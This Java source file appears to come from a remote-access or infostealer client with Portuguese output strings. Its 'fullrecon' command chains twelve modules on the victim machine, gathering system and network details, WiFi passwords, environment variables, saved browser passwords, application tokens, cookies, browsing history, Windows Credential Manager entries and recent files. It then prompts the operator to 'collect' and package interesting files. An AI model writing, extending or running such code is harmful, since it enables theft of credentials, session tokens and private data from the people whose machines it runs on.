package br.com.introcdc.connect.client.commands.security;

import br.com.introcdc.connect.client.command.ClientCommand;
import br.com.introcdc.connect.client.command.ClientCommandEnum;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Map;

public class ClientCommandFullRecon extends ClientCommand {

    public ClientCommandFullRecon() {
        super("recon", "fullrecon");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        String timestamp = new SimpleDateFormat("dd/MM/yyyy HH:mm:ss").format(new Date());
        Map<String, ClientCommand> commands = ClientCommandEnum.getCommandMap();

        msg("╔══════════════════════════════════════════════════╗");
        msg("║        RECONHECIMENTO COMPLETO DO SISTEMA        ║");
        msg("║   Iniciado em: " + timestamp + "              ║");
        msg("╚══════════════════════════════════════════════════╝\n");

        String[] phases = {
                "info",         "1/12 - Informações do Sistema",
                "netinfo",      "2/12 - Informações de Rede",
                "netrecon",     "3/12 - Reconhecimento de Rede",
                "wifipass",     "4/12 - Senhas WiFi",
                "env",          "5/12 - Variáveis de Ambiente",
                "startup",      "6/12 - Programas de Inicialização",
                "browserpass",  "7/12 - Senhas dos Navegadores",
                "tokens",       "8/12 - Tokens de Aplicativos",
                "cookies",      "9/12 - Cookies dos Navegadores",
                "browserhistory", "10/12 - Histórico de Navegação",
                "credentials",  "11/12 - Credential Manager",
                "recent",       "12/12 - Arquivos Recentes",
        };

        int completed = 0;
        int failed = 0;

        for (int i = 0; i < phases.length; i += 2) {
            String cmd = phases[i];
            String desc = phases[i + 1];

            msg("\n▓▓▓ [" + desc + "] ▓▓▓");

            ClientCommand handler = commands.get(cmd);
            if (handler != null) {
                try {
                    handler.execute(cmd, "");
                    completed++;
                } catch (Exception e) {
                    msg("  ERRO: " + e.getMessage());
                    failed++;
                }
            } else {
                msg("  Comando '" + cmd + "' não encontrado.");
                failed++;
            }
        }

        String endTime = new SimpleDateFormat("dd/MM/yyyy HH:mm:ss").format(new Date());
        msg("\n╔══════════════════════════════════════════════════╗");
        msg("║          RECONHECIMENTO FINALIZADO               ║");
        msg("║   Finalizado em: " + endTime + "              ║");
        msg("║   Módulos executados: " + completed + "/12                        ║");
        if (failed > 0) {
            msg("║   Falhas: " + failed + "                                      ║");
        }
        msg("╚══════════════════════════════════════════════════╝");
        msg("> Use 'collect' para coletar e empacotar arquivos interessantes.");
    }
}
